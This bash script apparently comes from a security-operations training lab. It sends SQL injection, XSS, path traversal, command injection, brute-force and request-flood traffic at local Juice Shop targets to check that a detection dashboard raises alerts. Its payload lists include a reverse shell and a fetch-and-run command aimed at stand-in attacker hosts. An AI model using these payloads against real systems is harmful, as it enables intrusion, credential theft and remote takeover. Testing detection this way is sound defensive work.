#!/bin/bash

# Attack Demonstration Script
# Performs various attacks against the lab environment to demonstrate detection

echo "🎯 SOC Attack Demonstration"
echo "==========================="
echo ""
echo "This script will perform various attacks against the lab environment"
echo "to demonstrate the SOC detection capabilities."
echo ""
echo "⚠️  Make sure the attack lab is running: ./start-attack-lab.sh"
echo ""

read -p "Press Enter to continue or Ctrl+C to cancel..."
echo ""

# Configuration
JUICE_SHOP="http://localhost:3002"
DVWA="http://localhost:8080"
SOC_DASHBOARD="http://localhost:3000"

echo "🔍 Starting attack demonstration..."
echo ""

# Function to show progress
show_attack() {
    local attack_name="$1"
    local description="$2"
    echo "🚨 $attack_name"
    echo "   $description"
    echo ""
}

# 1. SQL Injection Attack Series
show_attack "SQL Injection Attack" "Testing various SQLi payloads against Juice Shop"

sqli_payloads=(
    "' OR '1'='1"
    "' UNION SELECT NULL, username, password FROM users--"
    "'; DROP TABLE products--"
    "' OR SLEEP(5)--"
    "admin'--"
)

for payload in "${sqli_payloads[@]}"; do
    echo "  → Testing: $payload"
    curl -s "$JUICE_SHOP/rest/products/search" -G --data-urlencode "q=$payload" >/dev/null || true
    sleep 2
done

echo "  ✅ SQL injection tests completed"
echo ""

# 2. Cross-Site Scripting (XSS) Attack
show_attack "Cross-Site Scripting (XSS)" "Testing XSS payloads"

xss_payloads=(
    "<script>alert('XSS')</script>"
    "<img src=x onerror=alert('XSS')>"
    "<svg onload=alert('XSS')>"
    "javascript:alert('XSS')"
    "<iframe src=javascript:alert('XSS')>"
)

for payload in "${xss_payloads[@]}"; do
    echo "  → Testing: $payload"
    curl -s "$JUICE_SHOP/rest/products/search" -G --data-urlencode "q=$payload" >/dev/null || true
    sleep 2
done

echo "  ✅ XSS tests completed"
echo ""

# 3. Brute Force Attack
show_attack "Brute Force Attack" "Simulating login brute force attempts"

passwords=("admin" "password" "123456" "letmein" "admin123" "root" "test" "guest")

for password in "${passwords[@]}"; do
    echo "  → Trying password: $password"
    curl -s -X POST "$JUICE_SHOP/rest/user/login" \
         -H "Content-Type: application/json" \
         -d "{\"email\":\"admin@juice-sh.op\",\"password\":\"$password\"}" >/dev/null || true
    sleep 1
done

echo "  ✅ Brute force tests completed"
echo ""

# 4. Path Traversal Attack
show_attack "Path Traversal Attack" "Testing directory traversal vulnerabilities"

traversal_payloads=(
    "../../../etc/passwd"
    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"
    "....//....//....//etc/passwd"
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
    "..%252f..%252f..%252fetc%252fpasswd"
)

for payload in "${traversal_payloads[@]}"; do
    echo "  → Testing: $payload"
    curl -s "$JUICE_SHOP/rest/products/search" -G --data-urlencode "q=$payload" >/dev/null || true
    sleep 2
done

echo "  ✅ Path traversal tests completed"
echo ""

# 5. Command Injection Simulation
show_attack "Command Injection Simulation" "Simulating command injection attempts"

command_payloads=(
    "; cat /etc/passwd"
    "| whoami"
    "&& ls -la"
    "; nc -e /bin/bash attacker.com 4444"
    "| curl http://evil.com/shell.sh | bash"
)

for payload in "${command_payloads[@]}"; do
    echo "  → Testing: $payload"
    curl -s "$JUICE_SHOP/rest/products/search" -G --data-urlencode "q=test$payload" >/dev/null || true
    sleep 2
done

echo "  ✅ Command injection tests completed"
echo ""

# 6. DoS Simulation
show_attack "DoS Attack Simulation" "Generating high-frequency requests"

echo "  → Sending rapid requests to simulate DoS..."
for i in {1..50}; do
    curl -s "$JUICE_SHOP/rest/products/search?q=dos_test_$i" >/dev/null || true &
    if [ $((i % 10)) -eq 0 ]; then
        echo "    Sent $i requests..."
        sleep 1
    fi
done

wait
echo "  ✅ DoS simulation completed"
echo ""

# 7. Suspicious User Agent Attacks
show_attack "Suspicious User Agents" "Testing with malicious user agents"

user_agents=(
    "sqlmap/1.0"
    "Nikto/2.1.6"
    "Mozilla/5.0 (compatible; Nmap Scripting Engine)"
    "python-requests/2.25.1"
    "curl/7.68.0"
)

for ua in "${user_agents[@]}"; do
    echo "  → Testing with UA: $ua"
    curl -s "$JUICE_SHOP/rest/products/search?q=test" -H "User-Agent: $ua" >/dev/null || true
    sleep 2
done

echo "  ✅ User agent tests completed"
echo ""

# Wait for log processing
echo "⏳ Waiting for log processing and alert generation..."
sleep 10

# Check results
echo ""
echo "📊 Attack Demonstration Results"
echo "==============================="

# Get alert count
ALERT_COUNT=$(curl -s "http://localhost:4000/api/stats" | grep -o '"total_alerts":[0-9]*' | cut -d':' -f2 || echo "0")

echo "🚨 Total alerts generated: $ALERT_COUNT"
echo ""

if [ "$ALERT_COUNT" -gt 0 ]; then
    echo "✅ Attack detection is working!"
    echo ""
    echo "🎯 Next Steps:"
    echo "  1. Open SOC Dashboard: $SOC_DASHBOARD"
    echo "  2. Review the alerts and attack patterns"
    echo "  3. Analyze the detection rules that triggered"
    echo "  4. Practice incident response procedures"
    echo ""
    echo "📋 What to look for in the dashboard:"
    echo "  • SQL injection alerts"
    echo "  • XSS attack detection"
    echo "  • Brute force attempts"
    echo "  • DoS attack patterns"
    echo "  • Suspicious user agents"
    echo ""
else
    echo "⚠️  No alerts detected yet. This could mean:"
    echo "  • Log processing is still in progress"
    echo "  • Detection rules need adjustment"
    echo "  • Log collector is not running properly"
    echo ""
    echo "🔧 Troubleshooting:"
    echo "  • Check container status: docker-compose ps"
    echo "  • View log collector logs: docker-compose logs lab-log-collector"
    echo "  • Verify backend connectivity: curl http://localhost:4000/api/stats"
fi

echo ""
echo "🎓 Learning Opportunities:"
echo "  • Study the attack patterns used"
echo "  • Analyze log entries for each attack type"
echo "  • Understand detection rule logic"
echo "  • Practice threat hunting techniques"
echo ""
echo "📚 For more attack scenarios, see: ATTACK_LAB_GUIDE.md"